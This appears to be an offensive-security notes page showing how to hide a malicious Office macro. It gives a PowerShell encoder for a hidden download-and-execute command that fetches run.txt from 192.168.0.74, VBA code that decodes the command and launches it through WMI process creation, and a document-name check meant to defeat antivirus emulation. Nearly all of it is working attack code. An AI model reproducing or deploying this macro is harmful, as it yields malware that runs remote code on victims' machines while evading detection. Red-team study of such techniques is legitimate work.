# Other Obfuscation in MS Office

Convert the ASCII string to its decimal representation and then perform a Caesar cipher encryption&#x20;

## Use PowerShell to Convert String First

```powershell
$payload = "powershell -exec bypass -nop -w hidden -c iex((new-object system.net.webclient).downloadstring('http://192.168.0.74/run.txt'))"

[string]$output = ""

$payload.ToCharArray() | %{
    [string]$thischar = [byte][char]$_ + 17
    if($thischar.Length -eq 1)
    {
        $thischar = [string]"00" + $thischar $output += $thischar
    }
    elseif($thischar.Length -eq 2)
    {
    $thischar = [string]"0" + $thischar $output += $thischar
    }
    elseif($thischar.Length -eq 3)
    {
    $output += $thischar
    }
}
$output | clip
```

## Put the Converted String into VBA

<pre class="language-vba"><code class="lang-vba">Function Pears(Beets)
    Pears = Chr(Beets - 17)
End Function

Function Strawberries(Grapes)
    Strawberries = Left(Grapes, 3)
End Function

Function Almonds(Jelly)
    Almonds = Right(Jelly, Len(Jelly) - 3)
End Function

Function Nuts(Milk)
    Do
    Oatmilk = Oatmilk + Pears(Strawberries(Milk))
    Milk = Almonds(Milk)
    Loop While Len(Milk) > 0
    Nuts = Oatmilk
End Function

Function MyMacro()
    Dim Apples As String
    Dim Water As String
    
    Apples = "1291281361181311321211181251250490621181371181160491151381291141321320490621271281290 49062136049121122117117118127049062116049122118137057057127118136062128115123118116133 04913213813213311812606312711813306313611811511612512211812713305806311712813612712512 81141171321331311221271200570561211331331290750640640660740670630660710730630660660740 63066067065064115128128124063133137133056058058"
<strong>    Water = Nuts(Apples)
</strong><strong>    
</strong><strong>    GetObject(Nuts("136122127126120126133132075")).Get(Nuts("10412212706806711209713112811 6118132132")).Create Water, Tea, Coffee, Napkin
</strong>End Function
</code></pre>

## Bypass Heuristic Detection

The most AV emulates the execution of a doc, they rename it. So check the doc name when the macro runs

```vba
If ActiveDocument.Name <> Nuts("131134127127118131063117128116") Then
    Exit Function
End If
```
